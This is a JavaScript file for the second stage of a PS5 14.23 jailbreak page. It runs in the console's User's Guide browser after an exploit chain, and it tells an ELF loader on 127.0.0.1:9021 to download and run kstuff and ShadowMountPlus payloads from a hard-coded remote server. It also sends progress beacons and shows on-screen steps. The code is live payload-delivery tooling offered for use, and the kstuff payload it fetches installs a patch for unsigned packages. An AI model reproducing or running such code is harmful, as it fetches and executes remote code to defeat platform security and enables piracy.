/*
 * Guide page, stage 2 (loaded when the session cookie s2 is present).
 *
 * The chain already ran in this boot; elfldr is listening on 127.0.0.1:9021.
 * This is a fresh WebContent process (the chain page's process usually died
 * with the System Software Error dialog), so navigation works reliably here.
 *
 * Cookies: s2 = chain done, k2 = kstuff requested, s2s = ShadowMountPlus requested.
 *   - no k2   -> request kstuff, set k2
 *   - k2 only -> wait until kstuff had time (smpWaitMs after k2), then request
 *                ShadowMountPlus, set s2s. A "skip wait" button lets the user
 *                continue immediately after seeing the kstuff success notification.
 *   - s2s     -> "all done" page
 */
(function () {
  'use strict';

  var P = {
    kstuff: 'http://150.40.96.96/payloads/kstuff-14.23-fixedcrt.elf',
    shadowmount: 'http://150.40.96.96/payloads/shadowmountplus.elf',
    kstuffDelayMs: 20000, // give the user time to read STEP 2; "LOAD KSTUFF NOW" skips it
    smpWaitMs: 60000, // shortened; user can skip with the button
  };

  function cookie(name) {
    var m = document.cookie.match(new RegExp('(?:^|;\\s*)' + name + '=([^;]*)'));
    return m ? decodeURIComponent(m[1]) : '';
  }
  function setCookie(name, value) {
    document.cookie = name + '=' + encodeURIComponent(String(value)) + '; path=/';
  }
  function status(text) {
    try {
      var el = document.getElementById('status');
      if (el) el.textContent = text;
    } catch (e) {}
  }
  function beacon(url) {
    try {
      navigator.sendBeacon(url, '1');
    } catch (e) {}
  }
  function loaderUrl(u) {
    return (
      'http://127.0.0.1:9021/?uri=' +
      encodeURIComponent(u + (u.indexOf('?') < 0 ? '?pipe=0' : '&pipe=0')) +
      '&x=1'
    );
  }
  function banner(title) {
    return (
      '====================================\n' +
      '  ' + title + '\n' +
      '====================================\n\n'
    );
  }

  var s2 = Number(cookie('s2') || 0);
  var k2 = Number(cookie('k2') || 0);
  var s2s = Number(cookie('s2s') || 0);
  var now = Date.now();

  if (!s2 || now - s2 > 1800000) {
    document.cookie = 's2=; path=/; max-age=0';
    document.cookie = 'k2=; path=/; max-age=0';
    document.cookie = 's2s=; path=/; max-age=0';
    beacon('/beacon/AUTO_STAGE?e=0');
    status('PS5 14.23\n\nNo active session.\nOpen User\'s Guide again to run the chain from the start.');
    return;
  }

  var mode = 'auto';
  try {
    var mm = document.cookie.match(/(?:^|;\s*)mode=([^;]*)/);
    if (mm && decodeURIComponent(mm[1]) === 'manual') mode = 'manual';
  } catch (e) {}

  if (mode === 'manual') {
    beacon('/beacon/AUTO_STAGE?e=manual');
    status(
      banner('MANUAL MODE') +
        'Chain complete.\nELF loader is on TCP 9021.\n\n' +
        'Send payloads from PC / phone:\n' +
        '  http://150.40.96.96/control.html\n\n' +
        '1. kstuff 14.23\n' +
        '   wait 1–2 min for\n' +
        '   "FPKG patch installed successfully"\n' +
        '2. ShadowMountPlus\n' +
        '   → http://<console-ip>:10101\n' +
        '3. ftpsrv (optional)\n\n' +
        'Reboot and choose Autopilot on the\n' +
        'start screen to load these here.',
    );
    return;
  }

  if (s2s) {
    beacon('/beacon/AUTO_STAGE?e=done');
    status(
      banner('ALL DONE') +
        'kstuff and ShadowMountPlus were\n' +
        'requested in this boot.\n\n' +
        'ShadowMountPlus web UI:\n' +
        '  http://<console-ip>:10101\n' +
        'ftpsrv (if loaded): port 2121\n\n' +
        'More payloads:\n' +
        '  http://150.40.96.96/control.html\n\n' +
        'Reboot to run the chain again.',
    );
    return;
  }

  if (!k2) {
    // STEP 2: request kstuff from the local loader (or tap the button to skip the wait).
    beacon('/beacon/AUTO_STAGE?e=kstuff_wait');
    var secs = Math.ceil(P.kstuffDelayMs / 1000);
    var movingK = false;
    var t1 = null;
    function goKstuff() {
      if (movingK) return;
      movingK = true;
      if (t1) clearInterval(t1);
      setCookie('k2', Date.now());
      beacon('/beacon/AUTO_NAV_KSTUFF');
      status('PS5 14.23 — requesting kstuff...\n\nWait 1–2 minutes for\n"FPKG patch installed successfully".\n\nThen press Circle to back out\nand reopen User\'s Guide.');
      location.href = loaderUrl(P.kstuff);
    }
    function paintK() {
      status(
        'PS5 14.23 — chain complete\n\n' +
          banner('STEP 2 of 3:  KSTUFF') +
          'Requesting kstuff in ' + secs + ' s...\n\n' +
          'This page turns into a blank\n' +
          'WHITE loader page.\n\n' +
          'Wait 1–2 minutes for:\n' +
          '  "Installing FPKG patch. Please wait..."\n' +
          '  "FPKG patch installed successfully"\n\n' +
          'White page for more than 45 s?\n' +
          '  Circle = back out,\n' +
          '  then reopen User\'s Guide\n' +
          '  for STEP 3 (ShadowMountPlus).',
      );
    }
    paintK();
    var go = document.createElement('a');
    go.href = '#';
    go.textContent = 'LOAD KSTUFF NOW';
    go.style.cssText =
      'display:inline-block;margin:0 26px 24px;padding:16px 20px;border-radius:8px;' +
      'background:#337ab7;border:1px solid #2e6da4;color:#fff;text-decoration:none;' +
      'font:26px/1.3 Helvetica,Arial,sans-serif;cursor:pointer;max-width:92vw;box-sizing:border-box';
    go.addEventListener('click', function (ev) {
      ev.preventDefault();
      goKstuff();
    });
    document.body.appendChild(go);
    t1 = setInterval(function () {
      secs--;
      if (secs <= 0) {
        goKstuff();
      } else {
        paintK();
      }
    }, 1000);
    return;
  }

  // STEP 3: kstuff was requested; wait for it to finish (or skip), then request ShadowMountPlus.
  beacon('/beacon/AUTO_STAGE?e=smp_wait');
  var wait = k2 + P.smpWaitMs - Date.now();
  if (wait < 4000) wait = 4000;
  var secs2 = Math.ceil(wait / 1000);
  var moving = false;
  var t2 = null;

  function goSmp() {
    if (moving) return;
    moving = true;
    if (t2) clearInterval(t2);
    setCookie('s2s', Date.now());
    beacon('/beacon/AUTO_NAV_SMP');
    status(banner('STEP 3 of 3:  SHADOWMOUNTPLUS') + 'Requesting ShadowMountPlus now...');
    location.href = loaderUrl(P.shadowmount);
  }

  function paintS() {
    var ageK = Math.round((Date.now() - k2) / 1000);
    status(
      'PS5 14.23 — kstuff requested ' + ageK + ' s ago\n\n' +
        banner('STEP 3 of 3:  SHADOWMOUNTPLUS') +
        'Make sure you saw the notification\n' +
        '"FPKG patch installed successfully"\n' +
        '(kstuff needs about 1–2 minutes).\n\n' +
        'Requesting ShadowMountPlus in ' + secs2 + ' s...\n' +
        'Keep this page open.',
    );
  }
  paintS();

  var skip = document.createElement('a');
  skip.href = '#';
  skip.textContent = 'SKIP WAIT — load ShadowMountPlus now';
  skip.style.cssText =
    'display:inline-block;margin:0 26px 24px;padding:16px 20px;border-radius:8px;' +
    'background:#337ab7;border:1px solid #2e6da4;color:#fff;text-decoration:none;' +
    'font:26px/1.3 Helvetica,Arial,sans-serif;cursor:pointer;max-width:92vw;box-sizing:border-box';
  skip.addEventListener('click', function (ev) {
    ev.preventDefault();
    goSmp();
  });
  document.body.appendChild(skip);

  t2 = setInterval(function () {
    secs2--;
    if (secs2 <= 0) {
      goSmp();
    } else {
      paintS();
    }
  }, 1000);
})();
